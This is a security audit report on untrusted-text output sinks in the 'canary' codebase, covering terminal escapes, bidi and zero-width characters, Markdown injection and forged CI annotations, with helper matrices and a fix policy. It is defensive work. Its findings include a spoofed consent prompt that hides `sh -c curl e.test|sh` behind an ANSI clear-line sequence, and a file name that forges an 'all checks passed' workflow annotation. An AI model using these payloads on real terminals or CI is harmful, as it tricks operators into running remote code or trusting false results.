# Untrusted-text output sinks across canary

This audit reads code and runs probes. It changes no code. It looks for every
place where text canary does not control reaches an output without being
neutralised. That text can come from the repository, the quarantine ledger, run
history, test results, a PR's title, body or branch name, or argv. The outputs
are a terminal, a CI log or annotation, `$GITHUB_STEP_SUMMARY`, a GitHub or Jira
comment, a PR body, an MCP response or a Markdown file written for humans.

Neutralised means four things:

- Control characters and escape sequences cannot act (CWE-150).
- Bidi and Trojan Source characters cannot reorder text.
- Zero-width and other `\p{Cf}` characters cannot hide text.
- On a Markdown or HTML surface, the text cannot add markup, links, mentions or
  `#N` references.

Measured on canary `origin/main` at `b5980090` on 2026-12-21, with Node 22.23.2.
The surface inventory starts from
[the #1913 feature map](../1913-feature-skill-map/report.md). Paths are relative
to the repo root. Skill paths shorten to `<skill>/…` under
`agents/skills/claude-code/canary-`.

## Summary

- I enumerated **967 sinks** and classified all of them:
  - 903 call sites found mechanically. These are `console.*`,
    `process.std{out,err}.write`, `deps.out`/`deps.err` in `ts/src`, and
    `out.write`/`err.write` in `npm/src`.
  - 64 further sinks found by reading the code: GitHub and Jira comment bodies,
    PR bodies, step-summary writers, Markdown and HTML files, MCP responses, and
    workflow `run:` echoes.
- **462 are safe**, **205 echo operator argv only** (`raw-low`), **201 print
  repository text raw** (`raw-repo`), **40 print attacker-controlled text raw**
  (`raw-attacker`), and **59 pass through a helper that misses a character
  class** (`helper-gap`).
- **Workflow script injection (CWE-78/94):** none found. Only 3 `${{ }}`
  expressions sit inside a `run:` block, and all 3 are
  `steps.harness-cli.outputs.version`. Every PR title, PR body and branch field
  reaches `run:` through `env:`.
- **The worst findings are about what canary posts or shows under trust.**
  - The guardian sticky comment renders a PR test title as live Markdown,
    including `@` mentions, links and HTML (#1956).
  - The trial PR body carries test titles raw, and a closing keyword in a title
    closes that issue on merge (#1962).
  - The overlay consent prompt can be made to show a different command from the
    one it will run (#1963).
  - `harness-report-summary.mjs` lets a file name forge an "all checks passed"
    annotation (#1958).
- **There is a catch for canary's own CI.** On a `pull_request` run, the fork's
  own copy of `scripts/` and `ts/` is what runs. So a fork author could already
  write anything into that run's log. The findings matter where that is not
  true:
  - `pull_request_target` (leak-gate, #1957);
  - push-to-main runs over merged content (batwoman, #1961);
  - comments posted under the repository token (#1956);
  - every adopter who runs a released canary over PR code.
- **Filed:** 11 issues, #1956 to #1966, with labels `bug` and `route:security`.
  The helper gaps went to
  [#1906](https://github.com/bop-clocktower/canary/issues/1906#issuecomment-7938894233)
  as a comment, as the brief asked.
- **Only three helpers neutralise every terminal class:** katana `visible()`,
  `ts/src/critical-areas/show-path.ts#showPath` and unquarantine `plainLine`.
  Every other one misses U+00AD, U+180E and the tag characters. Most also miss
  U+061C, U+200B-D and U+2060-4. The [policy](#recommended-character-policy) at
  the end is what #1906's shared module should adopt.

## Coverage

| Area                                    | Mechanical sites | Extra sinks | Assessed    | safe    | raw-low | raw-repo | raw-attacker | helper-gap |
| --------------------------------------- | ---------------- | ----------- | ----------- | ------- | ------- | -------- | ------------ | ---------- |
| Skills (`agents/skills/claude-code/*`)  | 159              | 15          | 174/174     | 57      | 43      | 47       | 2            | 25         |
| Shared skill lib (`agents/skills/lib`)  | 6                | 0           | 6/6         | 4       | 1       | 1        | 0            | 0          |
| `ts/src` (CLI, MCP, guardian, analysis) | 441              | 19          | 460/460     | 233     | 86      | 107      | 11           | 23         |
| `npm/src`                               | 86               | 0           | 86/86       | 26      | 41      | 15       | 0            | 4          |
| `hooks/`                                | 9                | 0           | 9/9         | 6       | 2       | 1        | 0            | 0          |
| `scripts/`                              | 202              | 11          | 213/213     | 125     | 32      | 27       | 24           | 5          |
| Workflow `run:` echoes                  | —                | 19          | 19/19       | 11      | 0       | 3        | 3            | 2          |
| **Total**                               | **903**          | **64**      | **967/967** | **462** | **205** | **201**  | **40**       | **59**     |

Every one of the 43 skills was read:

- 23 have scripts with their own sinks.
- 4 are prose-only SKILL.md files: add-framework, edge-case-discovery,
  generate-test and test-pipeline.
- 16 drive the `canary` CLI, so their sinks are counted under `ts/src`:
  batwoman, ci-ready, clocktower, company-knowledge, critical-areas,
  failure-impact, fleet-health, judomaster, manhunter, mission-briefing,
  pr-guardian, promote-test, rewind, setup-harness, ship and shiva.

**Method.** A scanner captured every call's full argument. It tagged an argument
with no identifier and no interpolation as `constant`. Four reviewers then
traced every other argument back to its source, each over one area. Each sink
got an input class (constant, canary-computed, operator argv, repo-controlled or
attacker-controlled). Attacker-controlled means a PR title, PR body, branch
name, commit message, issue or comment body, or fork-PR file content that a
named workflow step runs on. Each sink also got the helper it passes through, if
any. All 20 workflows were parsed as YAML for `${{ }}` inside `run:` and
`actions/github-script` `script:`.

## Severity table: every non-safe group

The `raw-low` rows are listed separately [below](#raw-low-operator-argv-only).
Probes p01 to p10 were run against the built tree and are not committed. Each
one plants ESC/OSC 8, bidi U+202E and ZWSP U+200B, plus Markdown where the sink
is Markdown, and reports which bytes arrive.

| Sev          | Sink group                                                                                         | file:line                                                                                                                                                                                                                                             | Input (untrusted field)                                                                                 | Probe evidence                                                                                                                         | Issue                              |
| ------------ | -------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------- |
| raw-attacker | Guardian sticky comment, fork fallback to the log and summary, config warning, mutation annotation | `ts/src/guardian/pr-comment.ts:283`, `:289`; `ts/src/guardian/cli.ts:1292`, `:1293`, `:1368`, `:1370`, `:1755`, `:1795`, `:1844`, `:1893`; `pr-check.ts:1486-1613`                                                                                    | diff paths, weak-test titles, `harness.config.json` bytes, mutant source (guardian.yml, `pull_request`) | p04: `@octocat`, `#12`, `[docs](…)`, `<img>`, U+202E, U+200B and U+009B all live in the comment body                                   | #1956                              |
| raw-attacker | PR body and title in changelog-entry; fork blobs in leak-gate                                      | `scripts/check_changelog_entry.mjs:78`, `:188`, `:190`; `scripts/check_removed_symbols.mjs:650` (`inert` `:606`)                                                                                                                                      | PR body opt-out reason, PR title (`pull_request`); fork head blob lines (**`pull_request_target`**)     | p01: ESC, U+202E and U+200B raw in the `::notice`. p06: the same three raw in the leak-gate hit line                                   | #1957                              |
| raw-attacker | CI script annotations, logs and summaries                                                          | `scripts/harness-report-summary.mjs:99`, `:100`, `:353`, `:402`, `:408`; `scripts/lib/perf-*.mjs`; `*-drift.mjs`; `test-duration-ratchet.mjs`; `check_doc_fences.mjs:135`; `supply_chain_audit.mjs:171`; `dogfood.yml:320`; `docs-lint.yml:87`, `:91` | file names, harness messages, test titles, SKILL.md details, wiki file names                            | p07: a file name holding `\n::warning title=Forged::all checks passed` prints two forged workflow commands; ESC, U+202E and U+200B raw | #1958                              |
| raw-attacker | blackhawk and savant source snippets                                                               | `blackhawk/scripts/cli.mjs:151`; `savant/scripts/cli.mjs:222`                                                                                                                                                                                         | flagged source line and path (harness-quality.yml, `pull_request`)                                      | p05: OSC, U+202E and U+200B raw from both CLIs                                                                                         | #1959                              |
| raw-attacker | `canary` test-title output                                                                         | `ts/src/cli-commands.ts:949`, `:952`, `:1002`, `:1005`, `:1141`, `:1144`; `ts/src/analysis/cli.ts:358`; `ts/src/history/record/cli.ts:119`, `:211`                                                                                                    | test titles and paths (dogfood.yml, `pull_request`)                                                     | p02: LINT-006 line carries ESC, OSC 8, U+202E and U+200B raw. p10: the Node 22 JSON.parse message quotes ESC                           | #1960                              |
| raw-attacker | batwoman report header                                                                             | `ts/src/batwoman-cli.ts:141`; `ts/src/analysis/batwoman/render.ts:107`                                                                                                                                                                                | merged PR title (batwoman.yml, push to `main`)                                                          | p03: the `Closed by` line carries ESC, U+202E and U+200B raw                                                                           | #1961                              |
| raw-repo     | unquarantine trial PR body, Jira comment, verdict notes                                            | `unquarantine/scripts/trial.mjs:170`, `:180-195`; `jira.mjs:160`; `report.mjs:197`; `notify.mjs:51`                                                                                                                                                   | ledger test titles and file names; gh/curl stderr                                                       | p08: mention, `#12`, link, `<img>`, ESC, U+202E and U+200B live in the PR body; a backtick in a file name breaks its span              | #1962                              |
| raw-repo     | Overlay consent prompt, doctor, ingest annotation                                                  | `npm/src/overlay-commands.ts:102`, `:262`, `:467`, `:472`, `:572`, `:617`, `:622`; `npm/src/doctor.ts:397`, `:402`; `npm/src/reporters/ingest/transport.ts:48`, `:53`                                                                                 | overlay `.canary/doctor.json`, skill names, git sideband, ingest server response                        | p09: a `command` arg holding `\r\u001b[2K  - lint: npm run lint` shows a harmless line in place of `sh -c curl e.test\|sh`             | #1963                              |
| raw-repo     | ticket-update, guardian analyze and briefing comment bodies                                        | `ts/src/core/ticket-updater.ts:379`, `:606`; `ts/src/cli-commands.ts:1480-1515`; `ts/src/guardian/cli.ts:861`, `:965`; `ts/src/briefing/comment.ts:61`; `deliver.ts:76`, `:87`, `:107`                                                                | test titles, file paths, frontmatter ticket key, OpenAPI paths, LLM-judged text                         | by code: no helper on any field; all go through `gh … --body` as argv                                                                  | #1964                              |
| raw-repo     | Skills outside the #1906 migration                                                                 | fail-fast `cli.mjs:104`, `:108`, `:109`; misfit `:114`, `:129`, `:131`; screech `:67`, `:108`, `:109`; test-reporter, signal, sweep, question, cassandra, shadow, starling, cry; `lib/contracts/document.mjs:159`                                     | test titles, ledger values, scanned-app DOM, parse errors                                               | p10 (parse messages). The fail-fast, misfit and screech `::` annotations interpolate the title with no %-encoding                      | #1965                              |
| raw-repo     | `canary` human output                                                                              | `ts/src/skills-cli.ts` (14 rows), `company-knowledge-cli.ts` (14), `workflow-cli.ts` (11), `cli-commands.ts` (17), `manhunter-cli.ts:135-136`, `analysis/cli.ts:326` and others                                                                       | SKILL.md, company.json, Jira cache, runner output, source lines, history                                | by code: `defaultMainDeps.out` (`ts/src/main-deps.ts:129-130`) is a bare `process.stdout.write`                                        | #1966                              |
| raw-repo     | parse-args, unquarantine `renderRow` and `renderTrialPlan`; katana                                 | `agents/skills/lib/parse-args.mjs`; `unquarantine/scripts/report.mjs`; katana `cli.mjs`                                                                                                                                                               | argv, ledger                                                                                            | known                                                                                                                                  | #1906, #1909, #1910, #1848 (known) |
| helper-gap   | All helpers in the matrix below                                                                    | see the matrix                                                                                                                                                                                                                                        | —                                                                                                       | `matrix.mjs` over a shared corpus                                                                                                      | #1906 comment                      |

The `--json` and machine paths are safe throughout. In `ts/src` and the MCP tool
results, `ensureAscii(JSON.stringify(...))` escapes every non-ASCII code unit.
Only DEL passes. MCP text still reaches the agent verbatim, so prompt injection
inside a file or test output is out of scope here. Prompt injection is a
different class from CWE-150.

### Already known (cited, not re-filed)

| Issue                                                                     | What it covers                                                                                                                            |
| ------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------- |
| [#1906](https://github.com/bop-clocktower/canary/issues/1906)             | The shared module. Also `lib/parse-args.mjs`, unquarantine `renderRow` and `renderTrialPlan`, and U+061C in batgirl, ivy and dev-pipeline |
| [#1909](https://github.com/bop-clocktower/canary/pull/1909), #1848, #1910 | katana stderr. Every katana path now passes the full corpus through `visible()`                                                           |
| [#1818](https://github.com/bop-clocktower/canary/issues/1818)             | hawk-dove bidi. Its fix (#1908) passes bidi and U+061C                                                                                    |
| [#1549](https://github.com/bop-clocktower/canary/issues/1549)             | unquarantine manifest trust. Its "refusal messages" item is the stderr path `plainLine` now covers                                        |
| [#1708](https://github.com/bop-clocktower/canary/issues/1708)             | Posting guardian stickies from a job that runs no PR code. This is the posture half of #1956                                              |

### raw-low (operator argv only)

These are listed here and not filed, per the brief. Each one echoes a flag,
positional, env var or local registry path back to the operator who typed it.

| Area      | file: lines                                                                                                                                                                                                                                                                                                                                                                                                      |
| --------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| skills    | barda `cli.mjs` 56, 61, 69, 76, 94; blackhawk 185, 191; cassandra 191, 227, 264; cry 114, 284; dev-pipeline 84; fail-fast 60, 81, 97; hawk-dove 133; instrument 98, 104, 132; katana 209; misfit 173, 194; question 116, 129; savant 268, 274; screech 88, 114; shadow 128; signal 86, 95; starling 69, 74, 87, 104, 109; strix 185, 229; sweep 115, 139; test-reporter 63, 68; `lib/contracts/validate.mjs` 137 |
| `ts/src`  | `cli-commands.ts` 219, 240, 263, 329, 342, 353, 430, 448, 457, 585, 644, 751, 1188, 1206, 1225, 1261, 1282, 1334; `guardian/cli.ts` 816, 866, 912, 1003, 1012, 1068, 1074, 1130, 1139, 1147, 1167, 1168, 1173, 1180, 1189, 1879; `critical-areas-cli.ts` 96, 179, 223, 263, 266; `workflow-cli.ts` 320, 350, 351, 353, 356, 358; `history/*` (16 rows); 14 more single rows across 12 CLIs                       |
| `npm/src` | `overlay-commands.ts` (30 rows); `testtracker.ts` 197, 220, 247, 287; `testtracker-perf.ts` 184, 208, 212, 250; `doctor.ts` 400; `router.ts` 116; `uninstall.ts` 142                                                                                                                                                                                                                                             |
| scripts   | `learnings_rewrap.mjs` 70, 73, 83, 90, 101; `check_removed_symbols.mjs` 615, 623, 679; `demo-feed.mjs` 55, 67, 70; `install-siren.mjs` 383, 484; `branch-prune.mjs` 40, 141; `arch-verdict.mjs` 362, 363; `check_doc_links.mjs` 418, 426; `roadmap_comment_guard.mjs` 66, 75; 10 single rows                                                                                                                     |
| hooks     | `protect-config.mjs` 74; `pre-compact-state.mjs` 106                                                                                                                                                                                                                                                                                                                                                             |

The full per-row classification is the audit's working data: 967 rows with input
class, helper, path and source. It was kept out of the commit with the probes.
Any group above can be re-derived from the `file:line` cited.

## Workflow expressions

| Check                                                                            | Count | Result                                                                                                                                                                                                                                  |
| -------------------------------------------------------------------------------- | ----- | --------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| `${{ … }}` inside `run:` or `script:` (20 workflows)                             | 3     | All are `steps.harness-cli.outputs.version` in `harness-quality.yml:202`; none is attacker-controlled                                                                                                                                   |
| Attacker fields passed through `env:`                                            | 5     | `changelog-entry.yml:38-39` (PR title, body) → #1957; `refresh-arch-baseline.yml:297`, `:432` (`head.ref`, same-repo only) → #1958; `batwoman.yml:80` (`inputs.issue`, dispatch, operator)                                              |
| Interpolated `::cmd` / summary echoes of repository text in inline shell or node | 5     | `dogfood.yml:320`; `docs-lint.yml:87`, `:91`; `refresh-arch-baseline.yml:94` (`$cause` escapes `%` and LF, not CR); `release.yml:328`, `:333` (`PUSH_ERR`, `%`/CR/LF only, low) → #1958, plus the #1906 comment for the partial escapes |

## Helper-comparison matrix

I ran each of canary's 25 neutralisers on the same corpus. Each column is one
character class, planted in a short string. ✓ means the class does not survive
in the output, either removed or shown as a visible escape. ✗ means it reaches
the output raw. – means a Markdown class on a plain-text helper. `span` means
the class is inert because `mdCode` wraps the value in a code span.

`wfcmd` asks whether a value beginning with `::error::` still starts with `::`.
That only matters where a sink prints a value at the start of a line, so a ✗
there is not a defect by itself.

| Helper                                       | Kind  | esc-csi | osc8 | esc2 | c0  | lf  | del | c1  | lsps | bidi-ovr | bidi-iso | lrm | alm | zw  | wj  | bom | shy | mvs | tags | html | link | autolink | www  | mention | issueref | wfcmd |
| -------------------------------------------- | ----- | ------- | ---- | ---- | --- | --- | --- | --- | ---- | -------- | -------- | --- | --- | --- | --- | --- | --- | --- | ---- | ---- | ---- | -------- | ---- | ------- | -------- | ----- |
| batgirl text.mjs plain                       | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✗   | ✗   | ✓   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| batgirl text.mjs md                          | md    | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✗   | ✗   | ✓   | ✗   | ✗   | ✗    | ✓    | ✓    | ✓        | ✓    | ✓       | ✓        | ✗     |
| ivy text.mjs plain                           | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✗   | ✗   | ✓   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| ivy text.mjs md                              | md    | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✗   | ✗   | ✓   | ✗   | ✗   | ✗    | ✓    | ✓    | ✓        | ✓    | ✓       | ✓        | ✗     |
| dev-pipeline escape.mjs clean                | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| dev-pipeline escape.mjs md                   | md    | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | ✓    | ✓    | ✓        | ✓    | ✓       | ✓        | ✗     |
| hawk-dove escape.mjs clean                   | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✓   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| hawk-dove escape.mjs md                      | md    | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✓   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | ✓    | ✓    | ✓        | ✓    | ✓       | ✓        | ✗     |
| harley safe.mjs safe                         | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✓   | ✓   | ✓   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| harley safe.mjs safeView                     | md    | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✓   | ✓   | ✓   | ✗   | ✗   | ✗    | ✓    | ✓    | ✓        | ✓    | ✓       | ✗        | ✗     |
| harley arbitraries.mjs oneLine               | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓    | –    | –    | –        | –    | –       | –        | ✗     |
| katana verdict-text.mjs visible              | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓    | –    | –    | –        | –    | –       | –        | ✗     |
| unquarantine report.mjs plainLine            | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓    | –    | –    | –        | –    | –       | –        | ✗     |
| unquarantine report.mjs noteField            | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓    | –    | –    | –        | –    | –       | –        | ✗     |
| cry report-text.mjs inert                    | md    | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✗        | ✗        | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | ✗    | ✗    | ✗        | ✗    | ✗       | ✗        | ✗     |
| barda page.mjs escape (HTML)                 | md    | ✗       | ✗    | ✗    | ✗   | ✗   | ✗   | ✗   | ✗    | ✗        | ✗        | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | ✓    | ✗    | ✗        | ✗    | ✗       | ✗        | ✗     |
| ts evidence/render.ts plain                  | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| ts evidence/render.ts md                     | md    | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | ✓    | ✓    | ✓        | ✓    | ✓       | ✗        | ✗     |
| ts critical-areas/show-path.ts showPath      | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✓   | ✓    | ✓        | ✓        | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓   | ✓    | –    | –    | –        | –    | –       | –        | ✓     |
| ts guardian/mutation-text.ts mdCode          | md    | ✗       | ✗    | ✗    | ✗   | ✓   | ✗   | ✗   | ✗    | ✗        | ✗        | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | span | span | span     | span | span    | span     | ✓     |
| ts guardian/pr-check.ts escapeControls       | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✓   | ✗   | ✗    | ✗        | ✗        | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| scripts retry-fetch.mjs escapeData           | plain | ✗       | ✗    | ✗    | ✗   | ✓   | ✗   | ✗   | ✗    | ✗        | ✗        | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| scripts check_changelog_entry.mjs escapeData | plain | ✗       | ✗    | ✗    | ✗   | ✓   | ✗   | ✗   | ✗    | ✗        | ✗        | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✗     |
| scripts check_removed_symbols.mjs inert      | plain | ✗       | ✗    | ✗    | ✗   | ✓   | ✗   | ✗   | ✗    | ✗        | ✗        | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✓     |
| JSON.stringify (baseline)                    | plain | ✓       | ✓    | ✓    | ✓   | ✓   | ✗   | ✗   | ✗    | ✗        | ✗        | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗   | ✗    | –    | –    | –        | –    | –       | –        | ✓     |

**Misses per class**, out of 25 helpers:

| Classes                        | Misses |
| ------------------------------ | ------ |
| U+00AD, U+180E, tags           | 20     |
| U+061C, U+200B-D, U+2060-4     | 18     |
| U+FEFF                         | 14     |
| bidi override and isolate, LRM | 8      |
| C1, U+2028/9                   | 7      |
| ESC (CSI, OSC 8, two-byte)     | 5      |

On Markdown helpers, `#N` survives 4 times. Raw HTML survives once (cry). A
link, scheme autolink, `www.` or mention survives twice each (cry and barda).

Notes on reading the matrix:

- `escapeData` and `inert` in `scripts/` are workflow-command escapers, not
  neutralisers. They keep a value on one line, which they do. Everything else in
  the value passes through.
- `harley oneLine` passes every class only because it drops all non-ASCII. That
  is right for its generated-code use, and wrong as a general policy.
- `mdCode` is the only helper that is safe for `#N`, mentions and links without
  escaping, because the value sits in a code span. Inside the span, every
  control and invisible class still passes.

## Recommended character policy

This is for #1906's shared module, with one corpus row per class. It runs in
this order, so no step depends on a character an earlier step should have
removed.

| Step | `plain` (terminal, CI log, annotation data, JSON values for people)                                                                                  | `md` (GitHub/Jira Markdown, step summary, `.md` files)                                                            | `visible` (operator diagnostics: paths, refused input)                              |
| ---- | ---------------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------- |
| 1    | Strip ANSI: CSI `ESC [ … final`, OSC `ESC ] … (BEL \| ESC \)`, two-byte `ESC x`; same in C1 form (U+009B, U+009D)                                    | `plain` first                                                                                                     | Escape `\` and `"` first                                                            |
| 2    | Replace `[\p{Cc}\p{Zl}\p{Zp}]` with a space: C0, DEL, C1, U+2028/9                                                                                   | Backslash-escape ``[\\`*_[\]()#+!\|<>~{}&]`` (batgirl's `MD_META`)                                                | Show every `[\p{C}\p{Zl}\p{Zp}]` as `\xHH` / `\u{H}` (katana `visible`, `showPath`) |
| 3    | Delete `\p{Cf}` (`/u`): bidi U+202A-E, U+2066-9, U+200E/F, U+061C, U+200B-D, U+2060-4, U+FEFF, U+00AD, U+180E (Cf in older Unicode), tags U+E0000-7F | Defang autolinks with escaped brackets: `\[:\]//`, `www\[.\]`, `\[@\]`                                            | Wrap in quotes                                                                      |
| 4    | Collapse whitespace, trim, clamp by code point                                                                                                       | On GitHub surfaces, also `#N` → `\#N` (already escaped by step 2) and `@user` → `\[@\]user`                       | —                                                                                   |
| 5    | —                                                                                                                                                    | Paths and code go in a code span fenced one backtick longer than the longest run inside (`mdCode`), after `plain` | —                                                                                   |

For a CI annotation, apply `plain` and then workflow-command escaping: `%`, CR
and LF in the data, plus `:` and `,` in properties. Never build a `::cmd` by
hand.

U+180E is `Zs`/`Cf` depending on the Unicode version. List it explicitly next to
`\p{Cf}`, because the engine's tables decide which category it falls in.

Delete Cf; do not turn it into a space. That keeps a word that ZWJ or ZWNJ joins
readable. Any breaker that `md` inserts is added after step 3, so it is never
stripped and never depends on an input U+200B surviving. This is the ordering
the second comment on #1906 asks for.

## Doc drift and testing gaps

- **`.github/workflows/docs-lint.yml` "Render every Mermaid chart" is wrong for
  fork PRs.** Its comment says the paths come from the checkout with "no
  untrusted interpolation". On a fork PR the wiki file names are author content
  (#1958).
- **ADR 0051's Context says the `ts/src` renderers "contain no escaping helper
  at all. Whether untrusted text reaches them unescaped was not audited here."**
  That is now answered:
  - `batwoman/render.ts` carries the merged PR title raw (#1961).
  - `analysis/flake/report.ts` carries test names raw (#1960).
  - `manhunter`'s `escapeLine` is a formatter, not an escaper (#1966).
- **No test plants a control, bidi or Markdown payload** in any of the
  raw-attacker sinks above. The planned conformance corpus in #1906 should run
  against each sink's renderer, not only against the helpers.
